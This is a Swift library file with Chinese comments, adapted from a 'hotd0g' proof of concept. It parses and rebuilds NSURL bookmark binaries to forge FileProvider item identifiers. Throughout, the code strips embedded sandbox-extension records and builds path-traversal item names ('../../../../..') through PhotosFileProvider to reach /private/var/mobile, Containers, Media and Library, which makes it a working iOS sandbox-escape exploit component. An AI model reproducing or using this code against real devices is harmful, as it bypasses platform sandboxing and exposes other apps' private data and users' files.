// 本文件中的 NSURL 书签表结构重序列化与 FileProvider 相对路径构造改写自：
// - lostfnm/hotd0g（https://github.com/lostfnm/hotd0g，提交 7419636，GPL-3.0）的 `poc/hotd0g/Hotd0gShim.m`；
// - kolbicz/WQFiles（https://github.com/kolbicz/WQFiles，提交 6ffccb4，GPL-3.0-or-later）的 `WQHotdog.m`。
// 完整开源声明见仓库根目录 `THIRD_PARTY_NOTICES.md`。

import Foundation

/// `hotd0g` 书签二进制结构解析、扩展剥离与 FileProvider 标识符重编码（纯 Swift，Linux 与 Apple 平台同测）。
public enum Hotd0gBookmarkCodec: Sendable {
    /// FileProvider 条目标识符所在的书签 TOC 键。
    public static let fileProviderItemKey: UInt32 = 0x2070
    /// 书签内嵌读写沙盒扩展 TOC 键。
    public static let sandboxExtensionReadWriteKey: UInt32 = 0xF080
    /// 书签内嵌只读沙盒扩展 TOC 键。
    public static let sandboxExtensionReadOnlyKey: UInt32 = 0xF081
    /// UTF-8 字符串记录类型。
    public static let utf8StringRecordType: UInt32 = 0x0101
    /// 子偏移数组记录类型。
    public static let arrayRecordType: UInt32 = 0x0601

    public static let photosProviderIdentifier = "com.apple.mobileslideshow.PhotosFileProvider"
    public static let localStorageProviderIdentifier = "com.apple.FileProvider.LocalStorage"

    public static let mobileRoot = "/private/var/mobile"
    public static let containersRoot = "/private/var/mobile/Containers"
    public static let mediaRoot = "/private/var/mobile/Media"
    public static let libraryRoot = "/private/var/mobile/Library"

    /// 将路径规范化为 `/private/var/...` 形式（不消除未验证的符号链接，仅处理 `/var/` 前缀与多余斜杠）。
    public static func canonicalMobilePath(_ path: String) -> String {
        guard !path.isEmpty else { return "" }
        var normalized = (path as NSString).standardizingPath
        if normalized == "/var" || normalized.hasPrefix("/var/") {
            normalized = "/private" + normalized
        }
        return normalized
    }

    /// 判断给定路径是否位于 `hotd0g` 可达的 `mobile` 目录树下。
    public static func isReachableByHotd0g(_ path: String) -> Bool {
        guard !path.isEmpty, !path.contains("\0"), !path.contains("..") else { return false }
        let canonical = canonicalMobilePath(path)
        return canonical == mobileRoot
            || isUnder(canonical, root: containersRoot)
            || isUnder(canonical, root: mediaRoot)
            || isUnder(canonical, root: libraryRoot)
    }

    /// 计算 `PhotosFileProvider` 相对遍历条目名（`PhotosFileProvider` 自身位于 `Containers` 下第 4 层）。
    public static func photosRelativeItem(forPath path: String) -> String? {
        guard !path.isEmpty, !path.contains("\0"), !path.contains("..") else { return nil }
        let canonical = canonicalMobilePath(path)
        if canonical == mobileRoot {
            return "../../../../.."
        }
        if canonical == containersRoot {
            return "../../../.."
        }
        if canonical.hasPrefix(containersRoot + "/") {
            let tail = String(canonical.dropFirst(containersRoot.count + 1))
            return "../../../../" + tail
        }
        if canonical == mediaRoot {
            return "../../../../../Media"
        }
        if canonical.hasPrefix(mediaRoot + "/") {
            let tail = String(canonical.dropFirst(mediaRoot.count))
            return "../../../../../Media" + tail
        }
        if canonical == libraryRoot {
            return "../../../../../Library"
        }
        if canonical.hasPrefix(libraryRoot + "/") {
            let tail = String(canonical.dropFirst(libraryRoot.count))
            return "../../../../../Library" + tail
        }
        return nil
    }

    /// 解析 `fp:/<blob>/<provider>/<domain>/<item>` 中的 `<blob>` 签名段。
    /// `<blob>` 为 Base64 编码，自身可能包含 `/`，因此优先定位 `"/com."` 分界点。
    public static func parseCarrierBlob(fromFileProviderID fpid: String) -> String? {
        guard fpid.hasPrefix("fp:/"), fpid.count > 5 else { return nil }
        let body = String(fpid.dropFirst(4))
        if let providerRange = body.range(of: "/com."), providerRange.lowerBound > body.startIndex {
            let blob = String(body[..<providerRange.lowerBound])
            if !blob.isEmpty { return blob }
        }
        let parts = fpid.split(separator: "/", omittingEmptySubsequences: false)
        if parts.count >= 4, !parts[1].isEmpty {
            return String(parts[1])
        }
        return nil
    }

    /// 从载体书签二进制中提取 `0x2070` FileProvider `<blob>` 前缀。
    public static func extractCarrierBlob(from bookmark: Data) -> String? {
        guard let rawRecord = recordData(in: bookmark, forKey: fileProviderItemKey),
            let fpid = String(data: rawRecord, encoding: .utf8)
        else {
            return nil
        }
        return parseCarrierBlob(fromFileProviderID: fpid)
    }

    /// 读取书签中指定 TOC 键指向的原始记录内容与类型。
    public static func recordData(
        in bookmark: Data,
        forKey key: UInt32,
        recordTypeOut: inout UInt32?
    ) -> Data? {
        guard let headerLength = readUInt32LE(bookmark, at: 12),
            headerLength >= 16,
            Int(headerLength) <= bookmark.count
        else {
            return nil
        }
        let hdr = Int(headerLength)
        guard let recordOffset = findKeyOffset(in: bookmark, headerLength: hdr, key: key) else {
            return nil
        }
        let base = hdr + Int(recordOffset)
        guard let length = readUInt32LE(bookmark, at: base),
            let rtype = readUInt32LE(bookmark, at: base + 4),
            base + 8 + Int(length) <= bookmark.count
        else {
            return nil
        }
        recordTypeOut = rtype
        return bookmark.subdata(in: (base + 8)..<(base + 8 + Int(length)))
    }

    public static func recordData(in bookmark: Data, forKey key: UInt32) -> Data? {
        var ignored: UInt32?
        return recordData(in: bookmark, forKey: key, recordTypeOut: &ignored)
    }

    /// 剥离书签内嵌的 `0xF080` / `0xF081` 沙盒扩展记录，避免 `siriactionsd` 在旧系统上累积泄漏内核扩展槽位。
    public static func strippingSandboxExtensions(from bookmark: Data) -> Data {
        guard let headerLength = readUInt32LE(bookmark, at: 12),
            headerLength >= 16,
            Int(headerLength) <= bookmark.count
        else {
            return bookmark
        }
        let hdr = Int(headerLength)
        let hasRW = findKeyOffset(in: bookmark, headerLength: hdr, key: sandboxExtensionReadWriteKey) != nil
        let hasRO = findKeyOffset(in: bookmark, headerLength: hdr, key: sandboxExtensionReadOnlyKey) != nil
        guard hasRW || hasRO else { return bookmark }
        return rebuild(
            source: bookmark,
            replacementKey: nil,
            replacementPayload: nil,
            replacementType: 0,
            droppedKeys: [sandboxExtensionReadWriteKey, sandboxExtensionReadOnlyKey]
        ) ?? bookmark
    }

    /// 基于真实载体书签重编码 `0x2070` FileProvider 条目（同时自动剥离内嵌沙盒扩展记录）。
    public static func forgingFileProviderBookmark(
        carrierBookmark: Data,
        blob: String,
        provider: String,
        domain: String = "",
        item: String
    ) -> Data? {
        guard !blob.isEmpty, !provider.isEmpty, !item.isEmpty else { return nil }
        let fpid = "fp:/\(blob)/\(provider)/\(domain)/\(item)"
        let payload = Data(fpid.utf8)
        return rebuild(
            source: carrierBookmark,
            replacementKey: fileProviderItemKey,
            replacementPayload: payload,
            replacementType: utf8StringRecordType,
            droppedKeys: [sandboxExtensionReadWriteKey, sandboxExtensionReadOnlyKey]
        )
    }

    /// 构造合法的最小 `NSURL` 书签字节样本（供跨平台单元测试校验 TOC 重建、嵌套数组重定位与扩展剥离）。
    public static func makeSyntheticBookmark(
        records: [(key: UInt32, type: UInt32, payload: Data)]
    ) -> Data {
        let headerLength: UInt32 = 48
        var header = Data("book".utf8)
        appendUInt32LE(0, to: &header)  // offset 4: total size (patched below)
        appendUInt32LE(0x1004_0000, to: &header)  // offset 8: version/flags
        appendUInt32LE(headerLength, to: &header)  // offset 12: header length
        header.append(Data(repeating: 0, count: Int(headerLength) - header.count))

        var body = Data()
        appendUInt32LE(0, to: &body)  // offset 0 in body: first TOC offset

        var tocEntries: [(key: UInt32, offset: UInt32)] = []
        for item in records {
            let offset = appendRecord(to: &body, type: item.type, payload: item.payload)
            tocEntries.append((item.key, offset))
        }

        padTo4Bytes(&body)
        let tocOffset = UInt32(body.count)
        let count = UInt32(tocEntries.count)
        let tocSize = 20 + count * 12 - 8
        appendUInt32LE(tocSize, to: &body)
        appendUInt32LE(0xFFFF_FFFE, to: &body)
        appendUInt32LE(1, to: &body)  // toc ID
        appendUInt32LE(0, to: &body)  // next TOC
        appendUInt32LE(count, to: &body)
        for entry in tocEntries {
            appendUInt32LE(entry.key, to: &body)
            appendUInt32LE(entry.offset, to: &body)
            appendUInt32LE(0, to: &body)
        }

        writeUInt32LE(tocOffset, into: &body, at: 0)
        var out = header
        out.append(body)
        writeUInt32LE(UInt32(out.count), into: &out, at: 4)
        return out
    }

    // MARK: - 内部实现

    private static func isUnder(_ path: String, root: String) -> Bool {
        path == root || path.hasPrefix(root + "/")
    }

    private static func findKeyOffset(in bm: Data, headerLength: Int, key: UInt32) -> UInt32? {
        guard var tocOffset = readUInt32LE(bm, at: headerLength) else { return nil }
        var visited = Set<UInt32>()
        while tocOffset != 0, visited.count < 8, visited.insert(tocOffset).inserted {
            let t = headerLength + Int(tocOffset)
            guard let next = readUInt32LE(bm, at: t + 12),
                let count = readUInt32LE(bm, at: t + 16),
                count <= 256
            else {
                break
            }
            for idx in 0..<Int(count) {
                let entryPos = t + 20 + idx * 12
                guard let entryKey = readUInt32LE(bm, at: entryPos),
                    let entryOff = readUInt32LE(bm, at: entryPos + 4)
                else {
                    return nil
                }
                if entryKey == key {
                    return entryOff
                }
            }
            tocOffset = next
        }
        return nil
    }

    private static func rebuild(
        source: Data,
        replacementKey: UInt32?,
        replacementPayload: Data?,
        replacementType: UInt32,
        droppedKeys: Set<UInt32>
    ) -> Data? {
        guard let rawHdr = readUInt32LE(source, at: 12),
            rawHdr >= 16,
            Int(rawHdr) <= source.count
        else {
            return nil
        }
        let hdr = Int(rawHdr)
        let targetOldOffset: UInt32?
        if let replacementKey {
            guard let found = findKeyOffset(in: source, headerLength: hdr, key: replacementKey) else {
                return nil
            }
            targetOldOffset = found
        } else {
            targetOldOffset = nil
        }

        guard var tocOff = readUInt32LE(source, at: hdr) else { return nil }
        var tocBlocks: [(tocID: UInt32, entries: [(key: UInt32, offset: UInt32)])] = []
        var visitedTOC = Set<UInt32>()
        while tocOff != 0 {
            guard visitedTOC.count < 8, visitedTOC.insert(tocOff).inserted else { return nil }
            let t = hdr + Int(tocOff)
            guard let tid = readUInt32LE(source, at: t + 8),
                let next = readUInt32LE(source, at: t + 12),
                let count = readUInt32LE(source, at: t + 16),
                count <= 256
            else {
                return nil
            }
            var entries: [(key: UInt32, offset: UInt32)] = []
            for idx in 0..<Int(count) {
                let e = t + 20 + idx * 12
                guard let k = readUInt32LE(source, at: e),
                    let o = readUInt32LE(source, at: e + 4)
                else {
                    return nil
                }
                if droppedKeys.contains(k) { continue }
                entries.append((k, o))
            }
            tocBlocks.append((tid, entries))
            tocOff = next
        }
        guard !tocBlocks.isEmpty else { return nil }

        var body = Data()
        appendUInt32LE(0, to: &body)
        var memo: [UInt32: UInt32] = [:]
        var remappedBlocks: [(tocID: UInt32, entries: [(key: UInt32, offset: UInt32)])] = []

        for block in tocBlocks {
            var newEntries: [(key: UInt32, offset: UInt32)] = []
            for entry in block.entries {
                guard
                    let newOff = emitRecord(
                        source: source,
                        headerLength: hdr,
                        oldOffset: entry.offset,
                        into: &body,
                        memo: &memo,
                        leafOldOffset: targetOldOffset,
                        leafReplacement: replacementPayload,
                        leafType: replacementType,
                        depth: 0
                    )
                else {
                    return nil
                }
                newEntries.append((entry.key, newOff))
            }
            remappedBlocks.append((block.tocID, newEntries))
        }

        var tocOffsets: [Int] = []
        for block in remappedBlocks {
            padTo4Bytes(&body)
            tocOffsets.append(body.count)
            let count = UInt32(block.entries.count)
            let size = 20 + count * 12 - 8
            appendUInt32LE(size, to: &body)
            appendUInt32LE(0xFFFF_FFFE, to: &body)
            appendUInt32LE(block.tocID, to: &body)
            appendUInt32LE(0, to: &body)
            appendUInt32LE(count, to: &body)
            for item in block.entries {
                appendUInt32LE(item.key, to: &body)
                appendUInt32LE(item.offset, to: &body)
                appendUInt32LE(0, to: &body)
            }
        }

        for idx in 0..<(tocOffsets.count - 1) {
            writeUInt32LE(UInt32(tocOffsets[idx + 1]), into: &body, at: tocOffsets[idx] + 12)
        }
        writeUInt32LE(UInt32(tocOffsets[0]), into: &body, at: 0)

        var out = source.subdata(in: 0..<hdr)
        out.append(body)
        writeUInt32LE(UInt32(out.count), into: &out, at: 4)
        return out
    }

    private static func emitRecord(
        source: Data,
        headerLength: Int,
        oldOffset: UInt32,
        into body: inout Data,
        memo: inout [UInt32: UInt32],
        leafOldOffset: UInt32?,
        leafReplacement: Data?,
        leafType: UInt32,
        depth: Int
    ) -> UInt32? {
        guard depth <= 16 else { return nil }
        if let leafOldOffset, let leafReplacement, oldOffset == leafOldOffset {
            return appendRecord(to: &body, type: leafType, payload: leafReplacement)
        }
        if let cached = memo[oldOffset] {
            return cached
        }
        let base = headerLength + Int(oldOffset)
        guard let length = readUInt32LE(source, at: base),
            let rtype = readUInt32LE(source, at: base + 4),
            base + 8 + Int(length) <= source.count
        else {
            return nil
        }

        let newOff: UInt32
        if rtype == arrayRecordType {
            var childOffsets = Data()
            var cursor = 0
            while cursor + 4 <= Int(length) {
                guard let childOld = readUInt32LE(source, at: base + 8 + cursor),
                    let childNew = emitRecord(
                        source: source,
                        headerLength: headerLength,
                        oldOffset: childOld,
                        into: &body,
                        memo: &memo,
                        leafOldOffset: leafOldOffset,
                        leafReplacement: leafReplacement,
                        leafType: leafType,
                        depth: depth + 1
                    )
                else {
                    return nil
                }
                appendUInt32LE(childNew, to: &childOffsets)
                cursor += 4
            }
            newOff = appendRecord(to: &body, type: arrayRecordType, payload: childOffsets)
        } else {
            let slice = source.subdata(in: (base + 8)..<(base + 8 + Int(length)))
            newOff = appendRecord(to: &body, type: rtype, payload: slice)
        }
        memo[oldOffset] = newOff
        return newOff
    }

    private static func appendRecord(to body: inout Data, type: UInt32, payload: Data) -> UInt32 {
        padTo4Bytes(&body)
        let offset = UInt32(body.count)
        appendUInt32LE(UInt32(payload.count), to: &body)
        appendUInt32LE(type, to: &body)
        body.append(payload)
        padTo4Bytes(&body)
        return offset
    }

    private static func padTo4Bytes(_ data: inout Data) {
        while data.count % 4 != 0 {
            data.append(0)
        }
    }

    private static func readUInt32LE(_ data: Data, at offset: Int) -> UInt32? {
        guard offset >= 0, offset + 4 <= data.count else { return nil }
        let b0 = UInt32(data[data.index(data.startIndex, offsetBy: offset)])
        let b1 = UInt32(data[data.index(data.startIndex, offsetBy: offset + 1)]) << 8
        let b2 = UInt32(data[data.index(data.startIndex, offsetBy: offset + 2)]) << 16
        let b3 = UInt32(data[data.index(data.startIndex, offsetBy: offset + 3)]) << 24
        return b0 | b1 | b2 | b3
    }

    private static func appendUInt32LE(_ value: UInt32, to data: inout Data) {
        var le = value.littleEndian
        withUnsafeBytes(of: &le) { data.append(contentsOf: $0) }
    }

    private static func writeUInt32LE(_ value: UInt32, into data: inout Data, at offset: Int) {
        guard offset >= 0, offset + 4 <= data.count else { return }
        var le = value.littleEndian
        withUnsafeBytes(of: &le) { raw in
            data.replaceSubrange(offset..<(offset + 4), with: raw)
        }
    }
}
